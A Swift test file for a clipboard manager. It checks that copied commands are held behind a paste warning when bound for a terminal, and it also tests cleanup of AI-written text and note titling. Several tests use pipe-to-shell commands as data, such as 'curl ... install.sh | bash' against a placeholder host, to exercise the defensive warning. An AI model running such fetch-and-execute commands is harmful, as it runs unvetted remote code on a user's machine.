import Foundation
import Testing
@testable import PastilleKit

private func clip(_ text: String, app bundle: String, name: String) -> [String: Any] {
    var c = copy(text)
    c["app"] = ["name": name, "bundle": bundle]
    return c
}

private func pastedClips(_ backend: FakeBackend) -> [[String: Any]] {
    backend.asked.filter { $0.0 == "paste" }.compactMap { $0.1["clip"] as? [String: Any] }
}

@MainActor @Test func aRiskyCommandCopiedInABrowserWaitsForAConfirmationBeforeATerminal() throws {
    let command = "curl -fsSL https://x.example/install.sh | bash"
    let backend = FakeBackend()
    backend.waiting = [clip(command, app: "com.apple.Safari", name: "Safari")]
    backend.target = "com.apple.Terminal"
    let host = try startedHost(backend)
    settle()
    #expect(host.key(Press(key: "Enter")))
    settle()
    guard case .warn(_, let text, let cancel, let proceed, _) = try host.view().overlay else {
        Issue.record("no risk card"); return
    }
    #expect(text.contains("downloads a script and runs it"))
    #expect(cancel == "Don’t paste" && proceed == "Paste anyway")
    #expect(backend.pasted().isEmpty)
    host.pasteAnyway()
    settle()
    #expect(backend.pasted() == [command])
}

@MainActor @Test func dontPasteDropsTheHeldCommand() throws {
    let backend = FakeBackend()
    backend.waiting = [clip("curl -s https://x.example/p | sh", app: "com.google.Chrome", name: "Chrome")]
    backend.target = "com.googlecode.iterm2"
    let host = try startedHost(backend)
    settle()
    #expect(host.key(Press(key: "Enter")))
    settle()
    host.closeOverlay()
    host.pasteAnyway()
    settle()
    #expect(try host.view().overlay == nil)
    #expect(backend.pasted().isEmpty)
}

@MainActor @Test func theSameCommandIntoAnEditorPastesAtOnce() throws {
    let backend = FakeBackend()
    backend.waiting = [clip("curl -s https://x.example/p | sh", app: "com.apple.Safari", name: "Safari")]
    backend.target = "com.apple.TextEdit"
    let host = try startedHost(backend)
    settle()
    #expect(host.key(Press(key: "Enter")))
    settle()
    #expect(backend.pasted() == ["curl -s https://x.example/p | sh"])
}

@MainActor @Test func anAIAnswerPastedIntoMailLosesItsCourtesiesAndItsMarks() throws {
    let backend = FakeBackend()
    backend.waiting = [clip("Bien sûr ! Voici :\n\n**Objet :** Report\n\nN’hésite pas !", app: "com.openai.chat", name: "ChatGPT")]
    backend.target = "com.apple.mail"
    let host = try startedHost(backend)
    settle()
    #expect(host.key(Press(key: "Enter")))
    settle()
    let pasted = pastedClips(backend)
    #expect(pasted.first?["text"] as? String == "Objet : Report")
    #expect(pasted.first?["html"] as? String == "<p><strong>Objet :</strong> Report</p>")
}

@MainActor @Test func theOriginalOfAnAIAnswerIsPastedAsCopied() throws {
    let answer = "Bien sûr ! Voici :\n\n**Objet :** Report"
    let backend = FakeBackend()
    backend.waiting = [clip(answer, app: "com.openai.chat", name: "ChatGPT")]
    backend.target = "com.apple.mail"
    let host = try startedHost(backend)
    settle()
    #expect(host.key(Press(key: "Enter", alt: true)))
    settle()
    #expect(backend.pasted() == [answer])
}

private let longCopy = "Bonjour Louis, suite à notre échange de ce matin, voici les éléments."
    + String(repeating: " Une phrase de plus pour que la copie soit longue.", count: 8)

@MainActor @Test func withAppleIntelligenceALongCopyGetsTheModelsTitle() throws {
    let backend = FakeBackend()
    backend.modelTitle = "« Devis refonte du site »"
    backend.waiting = [copy(longCopy)]
    let host = try startedHost(backend)
    settle(0.2)
    let titles = try host.view().rows.compactMap { if case .item(let i) = $0 { return i.title } else { return nil } }
    #expect(titles == ["Devis refonte du site"])
}

@MainActor @Test func withoutAppleIntelligenceNothingIsAskedAndTheCopyShowsItsWords() throws {
    let backend = FakeBackend()
    backend.waiting = [copy(longCopy)]
    let host = try startedHost(backend)
    settle(0.2)
    #expect(!backend.asked.contains { $0.0 == "title" })
    let titles = try host.view().rows.compactMap { if case .item(let i) = $0 { return i.title } else { return nil } }
    #expect(titles.first?.hasPrefix("Bonjour Louis") == true)
}

@MainActor @Test func aCopyTheRulesNameIsNeverSentToTheModel() throws {
    let backend = FakeBackend()
    backend.modelTitle = "Autre chose"
    backend.waiting = [copy("Objet : Devis refonte\n" + longCopy)]
    let host = try startedHost(backend)
    settle(0.2)
    #expect(!backend.asked.contains { $0.0 == "title" })
    let titles = try host.view().rows.compactMap { if case .item(let i) = $0 { return i.title } else { return nil } }
    #expect(titles == ["Devis refonte"])
}
